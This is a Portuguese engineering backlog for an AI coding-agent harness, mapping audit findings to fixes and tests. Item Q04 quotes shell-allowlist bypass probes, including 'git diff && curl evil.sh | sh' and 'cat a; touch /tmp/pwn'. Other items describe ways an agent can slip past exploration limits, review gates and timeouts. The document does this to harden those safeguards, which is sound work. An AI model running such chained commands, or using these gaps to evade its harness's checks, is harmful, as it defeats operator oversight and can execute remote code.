| A85 | M3 e o gatilho G2 (LSP) | **Um run real do workflow `spec` escreveu a SPEC-0017** (`20261007T105559-261b5e`, aprovado pelo revisor, portões verdes) — fecha a parte pendente do M3 —, e a SPEC-0017 foi implementada por decisão do operador antes do G2: ferramentas nativas `lsp_*` só leitura com cliente LSP próprio (ADR-0029), opt-in em `[[lsp.servers]]`. Nenhum perfil padrão lista `lsp_*` (opt-in também no perfil) | `b448f42`, `5999d06`, `5fe2881`; `test/lsp/`, `test/config/lsp-servers.test.ts` |

## 5. Rastreabilidade

### 5.1 Júri (H01–H30)

| Origem | Destino | Observação |
|---|---|---|
| H01 | Q06 | — |
| H02 | Q07 | — |
| H03 | Q08 | — |
| H04 | Q09 | — |
| H05 | Q11 | D5 arbitra o oráculo |
| H06 | Q13 | — |
| H07 | Q06 (leitura de `cached_tokens`) + Q12 | — |
| H08 | Q03 | fundido com RC-P0-5 |
| H09 | Q16 | — |
| H10 | Q19 | — |
| H11 | Q17 | A7 |
| H12 | Q05 (kill de grupo) + Q20 | A4: teto de tempo já existe |
| H13 | Q18 | — |
| H14 | Q10 | fundido com RC-P1-13 |
| H15 | Q29 | condicionado a dado |
| H16 | Q26 | cascata condicionada a dado |
| H17 | Q24 | A6 |
| H18 | Q25 | — |
| H19 | Q30 | — |
| H20 | Q04 (c1–c2) + Q28 (c3–c4) | — |
| H21 | Q15 | — |
| H22 | Q14 | — |
| H23 | Q31 | fundido com RC-P2-18; decisão do operador |
| H24 | Q34 | — |
| H25 | Q35 | — |
| H26 | Q36 | A11 |
| H27 | Q37 | — |
| H28 | Q38 | — |
| H29 | Q39 | — |
| H30 | Q32 | A5 |

### 5.2 Revisão cética (18)

| Origem | Destino | Observação |
|---|---|---|
| RC-P0-1 resultado não-ok vira sucesso | Q01 | — |
| RC-P0-2 allowlist contornável | Q04 | — |
| RC-P0-3 timeout não mata grupo | Q05 | — |
| RC-P0-4 revisão inconclusiva aprova | Q02 (a) + Q23 (b, diff injetado) | — |
| RC-P0-5 limite de exploração driblável | Q03 | — |
| RC-P1-6 custo zero | Q06 | A1, A2 |
| RC-P1-7 `hx eval` | Q11 | — |
| RC-P1-8 retomada por fase | Q24 | A6 |
| RC-P1-9 resiliência 503/timeout | Q07 | A3 |
| RC-P1-10 feedback dos portões perde a cauda | Q21 | — |
| RC-P1-11 CORRECT recomeça do zero | Q22 | — |
| RC-P1-12 `events.jsonl` quadrático/sem redação/versionado | Q09 (+ aviso de `<projeto>/.ai/runs` rastreado em Q10) | "gravar só delta" descartado por D4 |
| RC-P1-13 eager skills em silêncio | Q10 | — |
| RC-P2-14 hook `security_monitor` morto | Q32 | — |
| RC-P2-15 symlink | Q27 | — |
| RC-P2-16 `delegate` com orçamento errado + import morto | Q15 (evento) + Q01 (import em `implement.ts:1`) | — |
| RC-P2-17 leituras paralelas | Q33 | condicionado a dado |
| RC-P2-18 jail para o `main` | Q31 | — |

### 5.3 Afirmações não confirmadas no código (sem item)

| Afirmação | Fonte | Verificação |
|---|---|---|
| "Não existe teto de tempo do run" | H12 | Falsa: `budget.ts:177` (ver A4) |
| "`minimatch` está no núcleo" | H30 | Falsa: só `.ai/hooks/protected_paths.ts:2` (A5) |
| "Não há `[prices]` no config do hx" | RC-P1-6 | Falsa para o repo hx (`config.toml:39`); vale para `init` e demo (A2) |
| "Workers que pedem rede caem em `local`" | C-M9 (via Júri) | Falsa: lançam erro (`workers/runner.ts:63-67`) |
| "Fallback só em 429" | Júri D9 | Imprecisa (A3) |
| "Handoff do ai-memory acontece no fim da run" | pedido Q45 | Imprecisa: é ferramenta do agente, não fase (A16) |

## 6. Itens

Formato: problema (evidência) · proposta · arquivos · esforço (P horas, M 1–3 dias,
G ≥1 semana) · risco · prioridade · critérios. "Run" refere-se a
`os-study-planner/.ai/runs/<id>` conforme os relatórios.

### Onda 1 — P0: verdade, segurança, custo e falhas

#### Q01 · Desfecho honesto de IMPLEMENT/CORRECT
- **Origem:** RC-P0-1; RC-P2-16 (import morto). **Problema:** `implement.ts:31,88` e `machine.ts:518-522` levam `max_iterations`/`interrupted`/`exploration_limit` a VALIDATE; run `20261003T135347-ee80f8` chegou a `agent_max_iterations` com 0 escritas e `phase_done IMPLEMENT ok:true`. `implement.ts:1` importa `childBudget` sem uso.
- **Proposta:** D2. O `AgentResult` passa a carregar `mutated` (já existe em `AgentLoop.mutated`); `max_iterations`/`exploration_limit` → `halted_no_progress`; `interrupted` → `halted_user`; `completed` sem escrita ("já cumpria") segue para VALIDATE.
- **Arquivos:** `src/workflows/implement.ts`, `src/orchestrator/machine.ts` (`runLegacy`), `src/kernel/runners.ts` (tipo do resultado, se preciso).
- **Esforço** P · **Risco** baixo (muda um desfecho que hoje mente) · **P0**

| # | Critério | Como se verifica |
|---|---|---|
| Q01.1 | Agente que termina em `max_iterations` sem escrita encerra o run com `outcome = halted_no_progress` | `test/workflows/runner.test.ts` "Q01.1": LLM falso só com `read_file` |
| Q01.2 | `exploration_limit` nunca leva a VALIDATE | mesmo arquivo "Q01.2": evento `phase_done IMPLEMENT next=FAIL` |
| Q01.3 | `completed` sem escrita continua chegando a VALIDATE | mesmo arquivo "Q01.3" |
| Q01.4 | `interrupted` vira `outcome = halted_user` | mesmo arquivo "Q01.4" |
| Q01.5 | `runLegacy` tem o mesmo comportamento de Q01.1–Q01.4 | `test/orchestrator/e2e-fake-llm.test.ts` "Q01.5" |
| Q01.6 | `implement.ts` não importa `childBudget` | inspeção de `src/workflows/implement.ts:1` |

#### Q02 · Revisão inconclusiva não é aprovação
- **Origem:** RC-P0-4(a). **Problema:** `machine.ts:778-796` devolve `approved: true` para `review_inconclusive` e `review_sem_veredito`; run `20261001T230914`: reviewer em `max_iterations`, run `completed`.
- **Proposta:** novo `outcome = completed_unreviewed` no `report.json` e no `run_end`/`workflow_end` quando os gates passaram mas a revisão não concluiu; `report.review.status` preservado.
- **Arquivos:** `src/orchestrator/machine.ts`, `src/workflows/implement.ts` (fase REVIEW).
- **Esforço** P · **Risco** baixo · **P0**
- **Emendado por [ADR-0031](../adr/ADR-0031-revisao-inconclusiva-nao-aprova-e-turno-final-sem-ferramentas-no-limite.md) (2026-10-08):** revisão sem veredito deixa de concluir a run. O revisor sempre recebe o turno final de veredito; sem veredito válido, `approved: false` e desfecho `halted_unreviewed` (retomável, sem CORRECT). `completed_unreviewed` não é mais produzido. Q02.1 e Q02.2 passam a esperar `halted_unreviewed` (`test/orchestrator/design.test.ts` "C2/ADR-0030").

| # | Critério | Como se verifica |
|---|---|---|
| Q02.1 | Reviewer em `max_iterations` gera `outcome = completed_unreviewed` | `test/orchestrator/design.test.ts` "Q02.1" |
| Q02.2 | Reviewer sem APROVADO/REPROVADO na 1ª linha gera `completed_unreviewed` | mesmo arquivo "Q02.2" |
| Q02.3 | `completed` só aparece com `review.status ∈ {approved, skipped}` ou revisão desligada | `test/workflows/runner.test.ts` "Q02.3" |

#### Q03 · Limite de exploração por efeito
- **Origem:** H08; RC-P0-5. **Problema:** `loop.ts:419-427` zera `readStreak` para qualquer tool `mutates` sem olhar o resultado (`:483` chama antes de inspecionar); `run_command` é `mutates: true` (`shell.ts:60`). O run de 30 iterações sem escrita teve 31 `run_command`: o corte não dispararia.
- **Proposta:** D3. `Tool` ganha `effect?(args, result) → "read"|"write"|"neutral"` (padrão: `mutates` e resultado começando com `ok:` → `write`; `ERRO`/`BLOQUEADO` → `read`). `run_command` implementa `effect` com hash de `git status --porcelain` antes/depois (fora de repo git: `write` só se exit=0 e o comando não está na lista de leitura `cat|ls|grep|git diff|git log|git status|head|tail|wc|find`). `note_append` continua neutro.
- **Arquivos:** W1-T1: `src/kernel/loop.ts`, `src/tools/registry.ts`. W1-T3: `src/tools/shell.ts` (o `effect` do `run_command`, depois do merge da T1).
- **Esforço** P · **Risco** cortes mais frequentes (medir na Q11) · **P0**

| # | Critério | Como se verifica |
|---|---|---|
| Q03.1 | 20 `run_command` de leitura seguidos disparam `exploration_limit` | `test/kernel/loop.test.ts` "Q03.1" |
| Q03.2 | 12 leituras + 1 `edit_file` com `ERRO` + 1 leitura → `exploration_nudge` emitido | mesmo arquivo "Q03.2" |
| Q03.3 | `run_command` que altera arquivo (hash do status muda) zera a sequência | `test/tools/shell.test.ts` "Q03.3" com `test/fake-ops.ts` |
| Q03.4 | `note_append` continua neutro | teste existente em `loop.test.ts` segue verde |
| Q03.5 | `mutated` só vira verdadeiro com efeito `write` | `loop.test.ts` "Q03.5" |

#### Q04 · Allowlist de shell por token, com compostos verificados
- **Origem:** RC-P0-2; H20 c1–c2. **Problema:** `shell.ts:27-31` compara prefixo de string sobre `head` e sobre o comando inteiro: `cat a; touch /tmp/pwn`, `git diff && curl evil.sh | sh` e `catapult --x` passam com `["git diff","cat"]` (RC, executado). Ao mesmo tempo `cd X && bun test` foi BLOQUEADO 2× nos runs.
- **Proposta:** fora do `yolo`: tokenizar; dividir em `&&`, `||`, `;`, `|`; cada parte precisa casar a allowlist **por token** (`cat` ≠ `catapult`; `git diff` ≠ `git push`); `cd <caminho dentro do root>` é neutro; recusar `` ` ``, `$(`, `>`, `<`, `\n` e `&` isolado. Filtros de pipe permitidos por padrão: `head`, `tail`, `grep`, `wc` (o hx já trunca a saída). A mensagem de BLOQUEADO diz qual parte e por quê.
- **Arquivos:** `src/tools/shell.ts`.
- **Esforço** P · **Risco** médio: comandos atuais (`… 2>&1 | tail`) — `2>&1` é permitido explicitamente · **P0**

| # | Critério | Como se verifica |
|---|---|---|
| Q04.1 | Os 3 comandos do probe da RC retornam `BLOQUEADO` | `test/tools/shell.test.ts` "Q04.1" |
| Q04.2 | `bun test src`, `git diff -- a.ts` e `bun test 2>&1 \| tail -50` continuam permitidos | mesmo arquivo "Q04.2" |
| Q04.3 | `git` liberado como `git diff` não libera `git push --force` | mesmo arquivo "Q04.3" (tabela de casos) |
| Q04.4 | `cd <dentro do root> && bun test` é permitido; `cd /tmp && bun test` não | mesmo arquivo "Q04.4" |
| Q04.5 | `yolo` mantém o comportamento atual | teste existente segue verde |

#### Q05 · Timeout mata o grupo de processos
- **Origem:** RC-P0-3; H12 c2 (parte). **Problema:** `local.ts:34` faz `proc.kill()` só no `bash`; `runShell("sleep 8 | cat", …, 1)` levou 8,0 s com `timedOut=true` (RC, executado). Mesmo padrão em `jail.ts:150` e `container.ts:102`. O timeout de 300 s dos portões (`gates.ts`) e de 180 s do `run_command` vira ficção.
- **Proposta:** `Bun.spawn` com `detached: true` e `process.kill(-pid, "SIGKILL")` no timeout em local e jail; em container, matar o processo do `docker exec` e o grupo remoto (análogo ao `remoteWatchdogCmd` do SSH, `ssh.ts:148`).
- **Arquivos:** `src/operations/local.ts`, `src/operations/jail.ts`, `src/operations/container.ts`.
- **Esforço** P · **Risco** baixo · **P0**

| # | Critério | Como se verifica |
|---|---|---|
| Q05.1 | `runShell("sleep 30 \| cat", cwd, 1)` retorna em < 2 s | `test/operations/local.test.ts` (novo) "Q05.1" medindo o tempo |
| Q05.2 | Nenhum `sleep 30` órfão depois do teste | mesmo teste: `pgrep -f "sleep 30"` vazio |
| Q05.3 | `JailOperations.run` com o mesmo pipeline respeita o timeout | `test/operations/jail.test.ts` "Q05.3" (skip se `ai-jail` ausente) |

#### Q06 · Custo em USD equivalente, com cache
- **Origem:** H01; RC-P1-6; H07 c1 (parte). **Problema:** `llm.ts:283` usa `{input:0,output:0}` quando o modelo não está em `prices`; `config.ts:329` default `{}`; template do `init` sem `[prices]` (`init.ts:95-115`) mas com `max_usd = 1.0`, que nunca dispara; `RawPayload.usage` (`llm.ts:28`) ignora `prompt_tokens_details.cached_tokens`. Todos os 5 reports têm `usd: 0`.
- **Proposta:** D1. Catálogo datado em `src/kernel/models.ts` (entrada, saída, cache) para os modelos vistos nos runs e no `config.toml` do hx; `prices` do config sobrescreve; `Usage` ganha `cachedInputTokens`; `report.spend` ganha `usdKnown`, `tokensCached`, `tokensUncached`; `hx doctor` lista modelos configurados sem preço; template do `init` comenta que o catálogo vale por padrão. Escrever a emenda ao ADR-0011.
- **Arquivos:** `src/kernel/models.ts`, `src/kernel/llm.ts`, `src/kernel/budget.ts`, `src/cli-commands/init.ts`, `src/cli.ts` (ramo `doctor`), `docs/adr/ADR-0011-*.md` (emenda).
- **Esforço** P · **Risco** tabela desatualizada → data na tabela + override · **P0**

| # | Critério | Como se verifica |
|---|---|---|
| Q06.1 | 1M tokens de entrada no modelo X do catálogo dão o USD esperado; a tabela tem data | `test/kernel/models.test.ts` "Q06.1" |
| Q06.2 | `prices` do config sobrescreve o catálogo | `test/kernel/llm.test.ts` "Q06.2" |
| Q06.3 | Modelo sem preço emite `cost_unknown` uma vez por run e o report marca `spend.usdKnown: false` | `test/workflows/runner.test.ts` "Q06.3" com modelo fictício |
| Q06.4 | `cached_tokens` do payload (streaming e não streaming) chega a `Usage` e ao `llm_call`, com preço próprio | `test/kernel/llm.test.ts` "Q06.4" com payload fixture |
| Q06.5 | `maxUsd` dispara `budget_stop` no runtime `model` com preço do catálogo | `test/orchestrator/e2e-fake-llm.test.ts` "Q06.5" (teto $0,001) |
| Q06.6 | `hx doctor` lista modelo configurado sem preço | `test/cli.test.ts` "Q06.6" |
| Q06.7 | ADR-0011 tem a emenda "custo = equivalente de API" | inspeção de `docs/adr/ADR-0011-*.md` |

#### Q07 · Resiliência do LLM: 5xx, `retry-after`, inatividade de stream
- **Origem:** H02; RC-P1-9. **Problema:** em `llm.ts:177-183` só 429 segue a cadeia; 503 aborta (run `20260917T013626`: 272 s e 736k tokens perdidos; `20261003T134604`: 503 `auth_unavailable` em 0,03 s com fallback configurado). `AbortSignal.timeout(this.timeout)` (`llm.ts:169`) é teto total e corta stream saudável e longo.
- **Proposta:** 502/503/504 com backoff exponencial + jitter (padrão 3 tentativas, teto 60 s, `retry-after`/`retry-after-ms`), depois `fallbackModels`; 400/401/403/404 sem retry; 401/403 do proxy com mensagem acionável ("refaça o login no CLIProxy / confira HX_PROXY_KEY"); em streaming, timeout de **inatividade** entre chunks; espera abortável pelo cancelamento. Evento `llm_retry`.
- **Arquivos:** `src/kernel/llm.ts`.
- **Esforço** P · **Risco** tempestade de retries → teto, jitter, cadeia finita · **P0**

| # | Critério | Como se verifica |
|---|---|---|
| Q07.1 | 503, 503, 200 → run `completed` com 2 eventos `llm_retry` | `test/kernel/fallback.test.ts` "Q07.1" |
| Q07.2 | 503 persistente no modelo A leva ao fallback B | mesmo arquivo "Q07.2" |
| Q07.3 | `retry-after` e `retry-after-ms` respeitados, teto 60 s | mesmo arquivo "Q07.3" com relógio falso |
| Q07.4 | 400/401/403/404 fazem exatamente 1 chamada | mesmo arquivo "Q07.4" |
| Q07.5 | Stream com chunk a cada 1 s e duração 5 s não aborta com timeout 2 s | `test/kernel/llm.test.ts` "Q07.5" com servidor Bun local |
| Q07.6 | Abort durante o backoff interrompe a espera | `fallback.test.ts` "Q07.6" |

#### Q08 · Preflight e classe de falha no report
- **Origem:** H03; Júri lacuna 11 (A10). **Problema:** 4 dos 5 `llm_error` são 401 ou proxy fora; aborts em 0,01–0,02 s saem `halted_llm_error` (`runner.ts:151-153`, `machine.ts:571-573`). Exceção não-LLM relança sem `report.json` (`runner.ts:155`).
- **Proposta:** `report.failureClass ∈ {provider, config, env, agent, budget, user}` sempre que `outcome ≠ completed`; preflight barato (`GET /models`, 0 tokens) antes da primeira chamada: 401 → `config`, ECONNREFUSED → `provider` com mensagem; desligável por `HX_NO_PREFLIGHT=1`; exceção não tratada grava `report.json` com `failureClass = agent` (ou `env`) antes de relançar.
- **Arquivos:** `src/kernel/preflight.ts` (novo), `src/workflows/runner.ts`, `src/orchestrator/machine.ts`, `src/workflows/types.ts`.
- **Esforço** P · **Risco** preflight falso-negativo bloqueia runs → flag de desligar · **P0**

| # | Critério | Como se verifica |
|---|---|---|
| Q08.1 | `failureClass` preenchido para 503, 401, proxy inacessível, exceção de tool e budget | `test/workflows/runner.test.ts` "Q08.1" (tabela de casos) |
| Q08.2 | Preflight classifica 401 como `config` e ECONNREFUSED como `provider` com a mensagem acionável | `test/kernel/preflight.test.ts` (novo) "Q08.2" |
| Q08.3 | Preflight faz 0 chamadas a `chat/completions` | mesmo arquivo "Q08.3" (contador do servidor falso) |
| Q08.4 | Exceção de um gate/hook gera `report.json` com `failureClass` antes de propagar | `runner.test.ts` "Q08.4" |
| Q08.5 | `HX_NO_PREFLIGHT=1` pula o preflight | `preflight.test.ts` "Q08.5" |

#### Q09 · Redação central e payload só por opt-in
- **Origem:** H04; RC-P1-12. **Problema:** `llm_call` grava `input: messages` e `output` (`loop.ts:342-343`), `llm_error` também (`:293`): 3,8 MB em 54 chamadas; logs versionados na demo. `redactForEvent` só nos workers (`workers/runner.ts:82-89`). `EventLog` cria o diretório no construtor (`events.ts:21`) — origem provável dos diretórios de run vazios.
- **Proposta:** D4. Loop emite `inputMessages`, `inputSha256`, `inputChars` e `outputChars`; com `HX_LOG_PAYLOADS=1` inclui o payload. `EventLog.emit` aplica a redação central (valores de env ≥ 8 chars, sempre `HX_PROXY_KEY`) em todo evento; `redactForEvent` migra para `src/kernel/redact.ts` e os workers importam de lá; diretório criado no primeiro `emit`; o exportador Langfuse só manda payload com opt-in.
- **Arquivos:** W1-T1: `src/kernel/loop.ts` (só os dois emits). W1-T5: `src/kernel/events.ts`, `src/kernel/redact.ts` (novo), `src/observability/langfuse.ts`, `src/workers/runner.ts`.
- **Esforço** P–M · **Risco** menos material para depurar → opt-in; Langfuse e TUI leem `llm_call` (TUI só tokens: `src/tui/providers.ts:121,253`) · **P0**

| # | Critério | Como se verifica |
|---|---|---|
| Q09.1 | Por padrão `llm_call`/`llm_error` não têm `input` nem `output` | `test/kernel/loop.test.ts` "Q09.1"; `jq 'select(.input)' events.jsonl` vazio |
| Q09.2 | Chave plantada num `tool_result` dá 0 ocorrências no `events.jsonl` | `test/kernel/events.test.ts` "Q09.2" |
| Q09.3 | `HX_LOG_PAYLOADS=1` grava payload, ainda redigido | `loop.test.ts` "Q09.3" |
| Q09.4 | Langfuse funciona sem payload e só recebe payload com opt-in | `test/observability/langfuse.test.ts` "Q09.4" |
| Q09.5 | Existe uma única implementação de redação | inspeção: `grep -rn "function redactForEvent" src` = 1, em `src/kernel/redact.ts` |
| Q09.6 | `EventLog` sem `emit` não cria diretório | `events.test.ts` "Q09.6" |
| Q09.7 | Tamanho do `events.jsonl` cresce linearmente: 50 chamadas com histórico crescente < 2× a soma dos tamanhos dos eventos sem payload | `loop.test.ts` "Q09.7" |

### Onda 2 — medir

#### Q10 · Higiene das eager skills e do diretório de runs
- **Origem:** H14; RC-P1-13; RC-P1-12 (aviso de `<projeto>/.ai/runs` versionado). **Problema:** `withEagerSkills` emite `eager_skill_missing` a cada fase (`machine.ts:184-190`); todo run da demo o emite; o perfil `main` afirma "a skill `tdd` está carregada".
- **Proposta:** `hx doctor` lista eager skills ausentes por perfil (exit ≠ 0) e avisa quando `<projeto>/.ai/runs` é rastreado pelo git; o run avisa uma vez antes da primeira fase; `[skills].strict_eager = true` aborta antes do LLM; perfis vanilla referenciam skills de forma condicional.
- **Arquivos:** `src/cli.ts` (`doctor`), `src/orchestrator/machine.ts`, `src/skills/*`, `src/config/index.ts` (chave `strict_eager`), `.ai/agents/*.md`.
- **Esforço** P · **Risco** nenhum · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q10.1 | `doctor` lista eager skills ausentes por perfil, exit ≠ 0 | `test/cli.test.ts` "Q10.1" com fixture |
| Q10.2 | `eager_skill_missing` sai uma vez por run, antes da primeira fase | `test/orchestrator/e2e-fake-llm.test.ts` "Q10.2" |
| Q10.3 | `strict_eager = true` aborta com `failureClass = config` e 0 chamadas de LLM | mesmo arquivo "Q10.3" |
| Q10.4 | `doctor` avisa se `<projeto>/.ai/runs` está rastreado | `cli.test.ts` "Q10.4" em repo temporário |
| Q10.5 | Nenhum perfil em `.ai/agents/` afirma skill "carregada" incondicionalmente | `grep -n "está carregada" .ai/agents/*.md` vazio |

#### Q11 · `hx eval`: suíte de regressão com oráculo e baseline
- **Origem:** H05; RC-P1-7; Top 10 (1º item, confirmado pelos dois relatórios). **Problema:** nada mede mudança de prompt/loop; o commit `31b71f3` entrou sem run que o validasse. Gates passam num no-op (run `20261003T135347`), logo `outcome` não é oráculo (D5).
- **Proposta:** `evals/<id>/` com `task.md` (formato TAREFA.md), `repo@sha` (salas 01–05 do `os-study-planner` num commit fixo) e `check.sh`; `hx eval <suite> --repeat k` roda cada tarefa num worktree descartável e grava JSONL por tentativa (`pass`, `outcome`, `failureClass`, `usdEquivalent`, `tokens`, `tokensCached`, `iterations`, `wall_s`, erros por ferramenta). Resumo: pass@1, pass^k, custo por tarefa resolvida; `provider`/`config` fora do denominador; comparador A×B com intervalo bootstrap e "dentro do ruído". Baseline em `evals/baselines/`.
- **Arquivos:** `src/eval/*` (novo), `src/cli-commands/eval.ts` (novo), `evals/` (novo), `evals/baselines/` (novo). A linha de dispatch em `src/cli.ts` fica com W2-T3.
- **Esforço** M (5 tarefas) · **Risco** custo e variância → k=3, commit fixo · **P0** (A9)

| # | Critério | Como se verifica |
|---|---|---|
| Q11.1 | `hx eval smoke --repeat 3` roda 5 tarefas e grava `evals/results/<ts>.jsonl` com os campos listados | teste de unidade com LLM falso + execução manual de 2 tarefas |
| Q11.2 | Cada `check.sh` falha no repo inicial | `hx eval smoke --check-oracles` sai com todas as tarefas exit ≠ 0 |
| Q11.3 | O veredito não chama LLM | inspeção de `src/eval/` + teste com contador de chamadas = 0 no veredito |
| Q11.4 | `provider` e `config` saem do denominador e aparecem à parte | teste do resumo "Q11.4" |
| Q11.5 | Comparador marca regressão > 1 tarefa ou > 25% em USD, e "dentro do ruído" pelo bootstrap | `test/eval/compare.test.ts` "Q11.5" com amostras sintéticas |
| Q11.6 | Resumo traz taxa de `edit_file` com ERRO e `run_command` BLOQUEADO | inspeção do resumo (decide Q26/Q28) |
| Q11.7 | Baseline k=3 versionado em `evals/baselines/` | o arquivo existe no commit |

#### Q12 · Cache medido e prefixo estável
- **Origem:** H07 c1–c3; Júri D11. **Problema:** nenhum `cached_tokens` em `src/` (Q06 passa a ler); sem `cacheHitRate` não se sabe se o reenvio é barato.
- **Proposta:** `report.spend.cacheHitRate`; teste de snapshot garantindo prefixo idêntico entre iterações sem compactação (steering e avisos já são anexados ao fim, `loop.ts:264-268,395`).
- **Arquivos:** `src/kernel/budget.ts` (agregado), `test/kernel/loop.test.ts`.
- **Esforço** P–M · **Risco** CLIProxy pode não repassar cache (lacuna L6) · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q12.1 | `report.spend.cacheHitRate` = `tokensCached / inputTokens` | `test/kernel/budget.test.ts` "Q12.1" |
| Q12.2 | Sem compactação, mensagens da iteração i são prefixo byte a byte das de i+1 | `loop.test.ts` "Q12.2" (snapshot) |
| Q12.3 | Num run real via CLIProxy, `cachedInputTokens` aparece ≠ ausente, ou a lacuna L6 é registrada como fechada negativamente | `jq` sobre `events.jsonl` de um run real |

#### Q13 · Gravar e reproduzir respostas (record/replay)
- **Origem:** H06. **Problema:** o e2e usa LLM falso escrito à mão; regredir a orquestração custa tokens reais.
- **Proposta:** seam de transporte no `LLMClient`; `HX_RECORD=<fita>` grava pares request/response redigidos (Q09); `HX_REPLAY=<fita>` reproduz com 0 chamadas ao proxy; request divergente falha com diff. Fita testa orquestração, não prompt.
- **Arquivos:** `src/kernel/llm.ts`, `src/kernel/tape.ts` (novo).
- **Esforço** M · **Risco** fitas frágeis · **P1** · **Depende de:** Q09

| # | Critério | Como se verifica |
|---|---|---|
| Q13.1 | Replay reproduz o `report.json` (exceto timestamps) com 0 chamadas ao proxy | `test/kernel/tape.test.ts` "Q13.1" |
| Q13.2 | Request divergente falha com diff legível | mesmo arquivo "Q13.2" (fita adulterada) |
| Q13.3 | A fita não contém `HX_PROXY_KEY` | mesmo arquivo "Q13.3" (grep = 0) |

#### Q14 · `hx stats` sobre o histórico de runs
- **Origem:** H22; Júri lacuna 9. **Problema:** 54 diretórios de run, 4 com `events.jsonl`, 5 com `report.json` na demo; ninguém sabe por quê.
- **Proposta:** agregação por perfil, modelo e fase (USD equivalente, tokens, `cacheHitRate`, `failureClass`, avisos recorrentes) e contagem de diretórios sem events/report.
- **Arquivos:** `src/cli-commands/stats.ts` (novo); dispatch em `src/cli.ts` (W2-T3).
- **Esforço** P · **Risco** nenhum · **P2**

| # | Critério | Como se verifica |
|---|---|---|
| Q14.1 | Totais de `hx stats` batem com `jq` no os-study-planner | execução manual + `test/cli-commands/stats.test.ts` "Q14.1" com fixture |
| Q14.2 | Lista avisos presentes em ≥ 2 runs | mesmo arquivo "Q14.2" |
| Q14.3 | Mostra quantos diretórios não têm `events.jsonl` nem `report.json` | mesmo arquivo "Q14.3" |

#### Q15 · Correlação pai/filho e orçamento do `delegate`
- **Origem:** H21; RC-P2-16. **Problema:** `subagent.ts:43` calcula `childBudget(budget, 0.3)` só para logar `childBudgetUsd` (`:59`), mas o runner real usa `childBudgetFrom` (`machine.ts:207`): o evento mente. Eventos de filhos não carregam caminho do agente.
- **Proposta:** logar o teto do runner efetivo; eventos de filho com `parentSpanId` e `agentPath`; hooks recebem `traceparent` no contexto.
- **Arquivos:** `src/tools/subagent.ts`, `src/tools/team.ts`, `src/hooks/registry.ts`.
- **Esforço** P · **Risco** baixo · **P2**

| # | Critério | Como se verifica |
|---|---|---|
| Q15.1 | `delegate.childBudgetUsd` = `maxUsd` do runner filho | `test/tools/subagent.test.ts` "Q15.1" |
| Q15.2 | Eventos de filho têm `runId`, `parentSpanId`, `agentPath` | `test/tools/team.test.ts` "Q15.2" |
| Q15.3 | Spend dos filhos + pai = `report.spend` | `team.test.ts` "Q15.3" |
| Q15.4 | Hooks recebem `traceparent` | `test/hooks/registry.test.ts` "Q15.4" |

### Onda 3 — robustez do loop (medida contra o baseline)

#### Q16 · Detector de chamada idêntica repetida
- **Origem:** H09. **Problema:** nada pega o mesmo `run_command`/`edit_file` falhando em sequência; o limite de exploração conta efeito, não repetição.
- **Proposta:** módulo `src/kernel/repetition.ts`: 3 chamadas consecutivas com mesmo nome+args → aviso; 5ª → corte `repetition_limit` (desfecho `halted_no_progress`, Q01); limiar por perfil.
- **Arquivos:** `src/kernel/repetition.ts` (novo), `src/kernel/loop.ts`.
- **Esforço** P · **Risco** falso positivo em polling → limiar por perfil · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q16.1 | 3 repetições → aviso; 5ª → `repetition_limit` | `test/kernel/repetition.test.ts` "Q16.1" + `loop.test.ts` "Q16.1" |
| Q16.2 | Corte aparece como evento e no `report.json` | `loop.test.ts` "Q16.2" |
| Q16.3 | A lógica fica em `repetition.ts`, não inline no loop | inspeção |

#### Q17 · Turno truncado (`finish_reason`)
- **Origem:** H11 (A7). **Problema:** `finish_reason` não é lido em nenhum lugar de `src/` (`RawPayload`/`RawChoice` em `llm.ts:17-28`); corte por `length` vira erro genérico de JSON (`registry.ts:56-61`); com gates ativos, JSON inválido vira `{}` (`loop.ts:441-446`, tratado em Q19).
- **Proposta:** `LLMReply.finishReason` (stream e não stream); com `length`, nenhuma tool do turno executa, cada uma recebe erro sintético, `tool_call_truncated` é emitido e o modelo recebe "resposta cortada; reenvie menor" até K vezes; perfis com `require_completion: true` só encerram com `complete_task{summary}`.
- **Arquivos:** W3-T2: `src/kernel/llm.ts`. W3-T1: `src/kernel/loop.ts`, `src/subagents/profiles.ts` (campo `require_completion`).
- **Esforço** P · **Risco** baixo · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q17.1 | `LLMReply.finishReason` exposto em stream e fora dele | `test/kernel/llm.test.ts` "Q17.1" |
| Q17.2 | `finishReason=length` não executa tools, emite `tool_call_truncated` e o FS não muda | `loop.test.ts` "Q17.2" |
| Q17.3 | `require_completion: true` não encerra sem `complete_task` (evento `completion_nudge`) | `loop.test.ts` "Q17.3" |

#### Q18 · Orçamento visível ao modelo
- **Origem:** H13. **Problema:** o reviewer foi cortado por `agent_max_iterations` sem aviso (run `20261001T230914`).
- **Proposta:** a partir de 50% de `maxIterations`, anexar `<budget>i/N iterações</budget>` ao fim, sem reescrever o prefixo.
- **Arquivos:** `src/kernel/loop.ts`.
- **Esforço** P · **Risco** apressar o fim → medir na Q11 · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q18.1 | Turnos ≥ 50% recebem o bloco `<budget>` | `loop.test.ts` "Q18.1" |
| Q18.2 | Q12.2 continua verde | `loop.test.ts` "Q12.2" |

#### Q19 · Gates com falha fechada explícita
- **Origem:** H10 (A10). **Problema:** `checkToolCall` (`hooks/registry.ts:68-80`) não captura exceção; JSON inválido vira `{}` antes do gate (`loop.ts:441-446`).
- **Proposta:** exceção num gate **nega** a tool, emite `hook_failed_closed`, o run continua; com gates ativos, JSON inválido devolve o mesmo `ERRO: argumentos não são JSON válido` sem chamar o gate; `failOpen: true` só por hook declarado.
- **Arquivos:** W3-T3: `src/hooks/registry.ts`, `src/hooks/loader.ts`. W3-T1: `src/kernel/loop.ts` (trecho de parse).
- **Esforço** P · **Risco** baixo · **P1**

| # | Critério | Como se verifica |
|---|---|---|
| Q19.1 | Gate que lança → tool negada, `hook_failed_closed`, run continua | `test/hooks/registry.test.ts` "Q19.1" |
| Q19.2 | Com gates, JSON inválido devolve o ERRO padrão e o gate não é chamado | `loop.test.ts` "Q19.2" |
| Q19.3 | `failOpen: true` só aceito em hook declarado | `test/hooks/loader.test.ts` "Q19.3" |

#### Q20 · Cancelamento dentro da tool e deadline do run
